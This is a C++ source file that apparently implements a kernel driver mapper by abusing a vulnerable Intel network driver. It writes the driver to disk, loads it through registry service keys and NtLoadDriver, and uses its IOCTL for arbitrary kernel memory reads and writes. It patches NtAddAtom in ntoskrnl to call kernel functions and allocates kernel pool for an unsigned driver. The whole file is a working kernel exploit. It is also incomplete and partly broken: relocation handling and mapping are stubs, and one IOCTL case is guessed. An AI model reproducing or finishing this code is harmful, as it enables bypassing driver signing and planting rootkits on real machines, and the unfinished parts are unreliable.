#include <Windows.h>
#include <iostream>
#include <fstream>
#include <vector>
#include <winternl.h>
#include "intel_driver.hpp"
#include <ntstatus.h>
#pragma comment(lib, "ntdll.lib")

typedef struct _MAP_IO_SPACE_BUFFER_INFO
{
	uint64_t case_number;
	uint64_t reserved;
	uint64_t return_value;
	uint64_t return_virtual_address;
	uint64_t physical_address_to_map;
	uint32_t size;
}MAP_IO_SPACE_BUFFER_INFO, * PMAP_IO_SPACE_BUFFER_INFO;
typedef enum class _POOL_TYPE {
	NonPagedPool,
	NonPagedPoolExecute = NonPagedPool,
	PagedPool,
	NonPagedPoolMustSucceed = NonPagedPool + 2,
	DontUseThisType,
	NonPagedPoolCacheAligned = NonPagedPool + 4,
	PagedPoolCacheAligned,
	NonPagedPoolCacheAlignedMustS = NonPagedPool + 6,
	MaxPoolType,
	NonPagedPoolBase = 0,
	NonPagedPoolBaseMustSucceed = NonPagedPoolBase + 2,
	NonPagedPoolBaseCacheAligned = NonPagedPoolBase + 4,
	NonPagedPoolBaseCacheAlignedMustS = NonPagedPoolBase + 6,
	NonPagedPoolSession = 32,
	PagedPoolSession = NonPagedPoolSession + 1,
	NonPagedPoolMustSucceedSession = PagedPoolSession + 1,
	DontUseThisTypeSession = NonPagedPoolMustSucceedSession + 1,
	NonPagedPoolCacheAlignedSession = DontUseThisTypeSession + 1,
	PagedPoolCacheAlignedSession = NonPagedPoolCacheAlignedSession + 1,
	NonPagedPoolCacheAlignedMustSSession = PagedPoolCacheAlignedSession + 1,
	NonPagedPoolNx = 512,
	NonPagedPoolNxCacheAligned = NonPagedPoolNx + 4,
	NonPagedPoolSessionNx = NonPagedPoolNx + 32,
} POOL_TYPE;
typedef struct _RTL_PROCESS_MODULE_INFORMATION
{
	HANDLE Section;
	PVOID MappedBase;
	PVOID ImageBase;
	ULONG ImageSize;
	ULONG Flags;
	USHORT LoadOrderIndex;
	USHORT InitOrderIndex;
	USHORT LoadCount;
	USHORT OffsetToFileName;
	UCHAR FullPathName[256];
} RTL_PROCESS_MODULE_INFORMATION, * PRTL_PROCESS_MODULE_INFORMATION;
typedef struct _RTL_PROCESS_MODULES
{
	ULONG NumberOfModules;
	RTL_PROCESS_MODULE_INFORMATION Modules[1];
} RTL_PROCESS_MODULES, * PRTL_PROCESS_MODULES;
typedef struct _GET_PHYS_ADDRESS_BUFFER_INFO
{
	uint64_t case_number;
	uint64_t reserved;
	uint64_t return_physical_address;
	uint64_t address_to_translate;
}GET_PHYS_ADDRESS_BUFFER_INFO, * PGET_PHYS_ADDRESS_BUFFER_INFO;
struct RelocInfo
{
	ULONG64 address;
	USHORT* item;
	ULONG32 count;
};
struct ImportFunctionInfo
{
	std::string name;
	ULONG64* address;
};
struct ImportInfo
{
	std::string module_name;
	std::vector<ImportFunctionInfo> function_datas;
};

constexpr auto SystemModuleInformation = 11;
constexpr ULONG32 ioctl1 = 0x80862007;

typedef struct _COPY_MEMORY_BUFFER_INFO
{
	uint64_t case_number;
	uint64_t reserved;
	uint64_t source;
	uint64_t destination;
	uint64_t length;
}COPY_MEMORY_BUFFER_INFO, * PCOPY_MEMORY_BUFFER_INFO;

bool loadIntelByteCode(char* byte_code_start, size_t byte_code_size) {
	std::ofstream file_binary("intel_driver.sys", std::ios::out | std::ios::binary);
	if (!file_binary) {
		return false;
	}

	file_binary.write(byte_code_start, byte_code_size);
	return true;
}
bool RtlAdjustPriv(ULONG privLevel) {
	typedef NTSTATUS(*RtlAdjustPrivilege_t)(ULONG, BOOLEAN, BOOLEAN, PBOOLEAN);
	HMODULE hModule = GetModuleHandleA("ntdll.dll");
	if (!hModule) {
		return false;
	}

	RtlAdjustPrivilege_t RtlAdjustPrivilege = (RtlAdjustPrivilege_t)(GetProcAddress(hModule, "RtlAdjustPrivilege"));
	if (!RtlAdjustPrivilege) {
		return false;
	}

	BOOLEAN WasEnabled = false;
	NTSTATUS status = RtlAdjustPrivilege(privLevel, TRUE, FALSE, &WasEnabled);
	if (!NT_SUCCESS(status)) {
		return false;
	}

	return true;
}
bool startIntelDriver() {
	wchar_t intelDriverPath[MAX_PATH];
	GetFullPathNameW(L"intel_driver.sys", MAX_PATH, intelDriverPath, nullptr);
	std::string servicePath = "SYSTEM\\CurrentControlSet\\Services\\intel_driver";
	std::wstring driverPath = std::wstring(L"\\??\\") + intelDriverPath;

	HKEY hKey;
	LSTATUS status = RegCreateKeyA(HKEY_LOCAL_MACHINE, servicePath.c_str(), &hKey);
	if (status != ERROR_SUCCESS) {
		return false;
	}

	status = RegSetKeyValueW(hKey, NULL, L"ImagePath", REG_EXPAND_SZ, driverPath.c_str(), (DWORD)(driverPath.size() * sizeof(wchar_t)));
	if (status != ERROR_SUCCESS) {
		return false;
	}

	DWORD serviceTypeKernel = 1;
	status = RegSetKeyValueA(hKey, NULL, "Type", REG_DWORD, &serviceTypeKernel, sizeof(DWORD));
	if (status != ERROR_SUCCESS) {
		return false;
	}


	typedef NTSTATUS(*NtLoadDriver_t)(PUNICODE_STRING);
	typedef NTSTATUS(*RtlInitUnicodeString_t)(PUNICODE_STRING, PCWSTR);
	HMODULE hModule = GetModuleHandleA("ntdll.dll");
	if (!hModule) {
		return false;
	}
	NtLoadDriver_t NtLoadDriver = (NtLoadDriver_t)GetProcAddress(hModule, "NtLoadDriver");
	RtlInitUnicodeString_t RtlInitUnicodeString = (RtlInitUnicodeString_t)GetProcAddress(hModule, "RtlInitUnicodeString");

	if (!NtLoadDriver || !RtlInitUnicodeString) {
		return false;
	}

	std::wstring service = L"\\Registry\\Machine\\System\\CurrentControlSet\\Services\\intel_driver";
	UNICODE_STRING unicodeService;
	RtlInitUnicodeString(&unicodeService, service.c_str());

	NTSTATUS status_load = NtLoadDriver(&unicodeService);
	if (!NT_SUCCESS(status_load)) {
		std::cout << "NtLoadDriver returned: 0x" << std::hex << status_load << "\n";
		return false;
	}
	return true;
}
bool MemCopy(uintptr_t source, uintptr_t destination, uintptr_t length) {
	HANDLE hDevice = CreateFileA("\\\\.\\Nal", GENERIC_ALL, 0, nullptr, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, NULL);
	if (!hDevice) {
		return false;
	}

	COPY_MEMORY_BUFFER_INFO buffer;
	buffer.case_number = 0x33;
	buffer.destination = destination;
	buffer.source = source;
	buffer.length = length;

	DWORD bytesReturned;
	bool status = DeviceIoControl(hDevice, ioctl1, &buffer, sizeof(buffer), nullptr, 0, &bytesReturned, nullptr);
	return status;
}
bool ReadKernelMemory(uintptr_t kernel_source, void* user_destination, size_t length) {
	if (!user_destination || length == 0) return false;

	HANDLE hDevice = CreateFileA("\\\\.\\Nal", GENERIC_READ | GENERIC_WRITE, 0, nullptr, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, NULL);
	if (hDevice == INVALID_HANDLE_VALUE) {
		return false;
	}

	COPY_MEMORY_BUFFER_INFO buffer = {};
	buffer.case_number = 0x33;            // keep what your driver expects
	buffer.source = kernel_source;        // kernel virtual address to read FROM
	buffer.destination = (uintptr_t)user_destination; // user buffer address to write TO
	buffer.length = length;

	DWORD bytesReturned = 0;
	const BOOL status = DeviceIoControl(hDevice, ioctl1, &buffer, sizeof(buffer), nullptr, 0, &bytesReturned, nullptr);

	CloseHandle(hDevice);
	return status == TRUE;
}

bool WriteKernelMemory(uintptr_t kernel_destination, const void* user_source, size_t length) {
	if (!user_source || length == 0) return false;

	HANDLE hDevice = CreateFileA("\\\\.\\Nal", GENERIC_READ | GENERIC_WRITE, 0, nullptr, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, NULL);
	if (hDevice == INVALID_HANDLE_VALUE) {
		return false;
	}

	COPY_MEMORY_BUFFER_INFO buffer = {};
	buffer.case_number = 0x34;            // example: driver may have a separate case for write; verify with driver
	buffer.source = (uintptr_t)user_source; // buffer in usermode to copy FROM
	buffer.destination = kernel_destination; // kernel virtual address to copy TO
	buffer.length = length;

	DWORD bytesReturned = 0;
	const BOOL status = DeviceIoControl(hDevice, ioctl1, &buffer, sizeof(buffer), nullptr, 0, &bytesReturned, nullptr);

	CloseHandle(hDevice);
	return status == TRUE;
}
bool ReadFileToMemory(std::string fileName, std::vector<BYTE>* image) {
	std::ifstream fileBinary(fileName, std::ios::binary);
	if (!fileBinary) {
		return false;
	}

	image->assign(std::istreambuf_iterator<char>(fileBinary), std::istreambuf_iterator<char>());
	return true;
}
bool GetPhysicalAddress(uintptr_t address, uintptr_t* out_physical_address) {
	GET_PHYS_ADDRESS_BUFFER_INFO phy_address_buffer_info = { 0 };
	phy_address_buffer_info.case_number = 0x25;
	phy_address_buffer_info.address_to_translate = address;

	HANDLE hDevice = CreateFileA("\\\\.\\Nal", GENERIC_ALL, 0, nullptr, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, nullptr);
	DWORD bytes;
	bool status = DeviceIoControl(hDevice, ioctl1, &phy_address_buffer_info, sizeof(phy_address_buffer_info), nullptr, 0, &bytes, NULL);
	*out_physical_address = phy_address_buffer_info.return_physical_address;
	return status;
}
uintptr_t MapIoSpace(uintptr_t physical_address, uintptr_t size) {
	MAP_IO_SPACE_BUFFER_INFO map_io_space_buffer = { 0 };
	map_io_space_buffer.case_number = 0x19;
	map_io_space_buffer.physical_address_to_map = physical_address;
	map_io_space_buffer.size = size;
	HANDLE hDevice = CreateFileA("\\\\.\\Nal", GENERIC_ALL, 0, nullptr, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, NULL);
	DWORD bytes;
	bool status = DeviceIoControl(hDevice, ioctl1, &map_io_space_buffer, sizeof(map_io_space_buffer), nullptr, 0, &bytes, nullptr);
	return map_io_space_buffer.return_virtual_address;
}
bool WriteToReadOnlyMemory(uintptr_t address, void* buffer, uintptr_t size) {
	uintptr_t physical_address = 0;
	if (!GetPhysicalAddress(address, &physical_address)) {
		return 0;
	}

	uintptr_t mapped_physical_memory = MapIoSpace(physical_address, size);
	if (!mapped_physical_memory) {
		return false;
	}

	bool result = MemCopy(mapped_physical_memory, (uintptr_t)buffer, size);
	return result;
}

PIMAGE_NT_HEADERS64 GetNtHeaders(void* image) {
	PIMAGE_DOS_HEADER dosHeader = (PIMAGE_DOS_HEADER)image;
	if (dosHeader->e_magic != IMAGE_DOS_SIGNATURE) {
		return nullptr;
	}

	PIMAGE_NT_HEADERS64 ntHeaders = (PIMAGE_NT_HEADERS64)((uintptr_t)image + dosHeader->e_lfanew);
	if (ntHeaders->Signature != IMAGE_NT_SIGNATURE) {
		return nullptr;
	}

	return ntHeaders;
}
std::vector<RelocInfo> getRelocs(void* image) {
	PIMAGE_NT_HEADERS64 ntHeaders = GetNtHeaders(image);
	if (!ntHeaders) {
		return {};
	}

	uintptr_t relocs_va = ntHeaders->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_BASERELOC].VirtualAddress;
	uintptr_t relocs_size = ntHeaders->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_BASERELOC].Size;

	PIMAGE_BASE_RELOCATION current_base_relocation = (PIMAGE_BASE_RELOCATION)((uintptr_t)image + relocs_va);

	return {};
}
uintptr_t GetKernelModuleAddress(std::string module_name) {
	ULONG bufferSize = 0;

	NTSTATUS status = NtQuerySystemInformation((SYSTEM_INFORMATION_CLASS)SystemModuleInformation, nullptr, 0, &bufferSize);
	if (status != STATUS_INFO_LENGTH_MISMATCH) {
		std::cerr << "Unexpected first call status: 0x" << std::hex << status << "\n";
		return 0;
	}

	void* buffer = VirtualAlloc(nullptr, bufferSize, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
	status = NtQuerySystemInformation((SYSTEM_INFORMATION_CLASS)SystemModuleInformation, buffer, bufferSize, &bufferSize);
	if (!NT_SUCCESS(status)) {
		std::cout << std::hex << status << std::endl;
		return 0;
	}
	
	PRTL_PROCESS_MODULES process_modules = (PRTL_PROCESS_MODULES)buffer;
	if (!buffer) {
		return 0;
	}

	for (int i = 0; i < process_modules->NumberOfModules; i++) {
		std::string current_module_name = std::string((char*)process_modules->Modules[i].FullPathName + process_modules->Modules[i].OffsetToFileName);
		if (_stricmp(current_module_name.c_str(), module_name.c_str()) == 0) {
			return (uintptr_t)process_modules->Modules[i].ImageBase;
		}
	}

	return 0;
}
uintptr_t GetKernelModuleExport(uintptr_t module_address, std::string export_name) {
	IMAGE_DOS_HEADER dos_header = { 0 };
	IMAGE_NT_HEADERS64 nt_header = { 0 };

	if (!MemCopy(module_address, (uintptr_t)&dos_header, sizeof(dos_header))) {
		std::cout << "failed to read module dos header" << std::endl;
		return 0;
	}
	if (!MemCopy(module_address + dos_header.e_lfanew, (uintptr_t)&nt_header, sizeof(nt_header))) {
		std::cout << "failed to read module nt headers" << std::endl;
		return 0;
	}

	if (dos_header.e_magic != IMAGE_DOS_SIGNATURE || nt_header.Signature != IMAGE_NT_SIGNATURE) {
		std::cout << "invalid pe format" << std::endl;
		return 0;
	}

	uintptr_t exports_rva = nt_header.OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_EXPORT].VirtualAddress;
	auto export_size = nt_header.OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_EXPORT].Size;

	PIMAGE_EXPORT_DIRECTORY export_directory = (PIMAGE_EXPORT_DIRECTORY)VirtualAlloc(nullptr, export_size, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
	if (!MemCopy((uintptr_t)(module_address + exports_rva), (uintptr_t)export_directory, export_size)) {
		std::cout << "failed to read exports" << std::endl;
		return 0;
	}


	const auto delta = reinterpret_cast<uint64_t>(export_directory) - exports_rva;

	const auto name_table = reinterpret_cast<uint32_t*>(export_directory->AddressOfNames + delta);
	const auto ordinal_table = reinterpret_cast<uint16_t*>(export_directory->AddressOfNameOrdinals + delta);
	const auto function_table = reinterpret_cast<uint32_t*>(export_directory->AddressOfFunctions + delta);

	for (int i = 0; i < export_directory->NumberOfNames; i++) {
		std::string current_export_name = std::string((char*)name_table[i] + delta);
		if (_stricmp(current_export_name.c_str(), export_name.c_str()) == 0) {
			return function_table[ordinal_table[i]];
		}
	}
	return 0;
}

template<typename T, typename ...A>
bool CallKernelFunction(T* out_result, uint64_t kernel_function_address, const A ...arguments) {
	constexpr auto call_void = std::is_same_v<T, void>;

	//if count of arguments is >4 fail
	static_assert(sizeof...(A) <= 4, "CallKernelFunction: Too many arguments, CallKernelFunction only can be called with 4 or less arguments");

	if constexpr (!call_void) {
		if (!out_result)
			return false;
	}
	else {
		UNREFERENCED_PARAMETER(out_result);
	}

	if (!kernel_function_address)
		return false;

	// Setup function call
	HMODULE ntdll = GetModuleHandleA("ntdll.dll");
	if (ntdll == 0) {
		return false;
	}

	const auto NtAddAtom = reinterpret_cast<void*>(GetProcAddress(ntdll, "NtAddAtom"));
	if (!NtAddAtom)
	{
		return false;
	}

	uint8_t kernel_injected_jmp[] = { 0x48, 0xb8, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0xff, 0xe0 };
	uint8_t original_kernel_function[sizeof(kernel_injected_jmp)];
	*(uint64_t*)&kernel_injected_jmp[2] = kernel_function_address;

	uintptr_t ntoskrnlAddr = GetKernelModuleAddress("ntoskrnl.exe");

	static uint64_t kernel_NtAddAtom = GetKernelModuleExport(ntoskrnlAddr, "NtAddAtom");
	if (!kernel_NtAddAtom) {
		return false;
	}

	if (!ReadKernelMemory(kernel_NtAddAtom, &original_kernel_function, sizeof(kernel_injected_jmp)))
		return false;

	if (original_kernel_function[0] == kernel_injected_jmp[0] &&
		original_kernel_function[1] == kernel_injected_jmp[1] &&
		original_kernel_function[sizeof(kernel_injected_jmp) - 2] == kernel_injected_jmp[sizeof(kernel_injected_jmp) - 2] &&
		original_kernel_function[sizeof(kernel_injected_jmp) - 1] == kernel_injected_jmp[sizeof(kernel_injected_jmp) - 1]) {
		return false;
	}

	// Overwrite the pointer with kernel_function_address
	if (!WriteToReadOnlyMemory(kernel_NtAddAtom, &kernel_injected_jmp, sizeof(kernel_injected_jmp)))
		return false;

	// Call function
	if constexpr (!call_void) {
		using FunctionFn = T(__stdcall*)(A...);
		const auto Function = reinterpret_cast<FunctionFn>(NtAddAtom);

		*out_result = Function(arguments...);
	}
	else {
		using FunctionFn = void(__stdcall*)(A...);
		const auto Function = reinterpret_cast<FunctionFn>(NtAddAtom);

		Function(arguments...);
	}

	// Restore the pointer/jmp
	return WriteToReadOnlyMemory(kernel_NtAddAtom, original_kernel_function, sizeof(kernel_injected_jmp));
}
uintptr_t AllocatePool(POOL_TYPE pool_type, uintptr_t size) {
	uintptr_t ntoskrnl = GetKernelModuleAddress("ntoskrnl.exe");
	uintptr_t allocatePoolAddr = GetKernelModuleExport(ntoskrnl, "ExAllocatePoolWithTag");
	
	uintptr_t allocated_pool = 0;
	if (!CallKernelFunction(&allocated_pool, allocatePoolAddr, pool_type, size, 'BwtE')) {
		std::cout << "failed to call kernel function" << std::endl;
		return 0;
	}

	return allocated_pool;
}

uintptr_t MapDriver(BYTE* byte) {
	std::vector<BYTE> buffer;
	ReadFileToMemory("driver.sys", &buffer);
	PIMAGE_NT_HEADERS64 nt_headers = GetNtHeaders(buffer.data());
	if (!nt_headers) {
		return 0;
	}
	ULONG image_size = nt_headers->OptionalHeader.SizeOfImage;
	void* local_image_base = VirtualAlloc(nullptr, image_size, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
	AllocatePool(POOL_TYPE::NonPagedPool, image_size);
	return 1;
}

int main() {
	RtlAdjustPriv(10);
	loadIntelByteCode((char*)intel_binary, sizeof(intel_binary));
	startIntelDriver();

	RtlAdjustPriv(20);
	if (!MapDriver(0)) {
		std::cout << "failed to map driver" << std::endl;
	}
	system("pause");
	return 0;
}
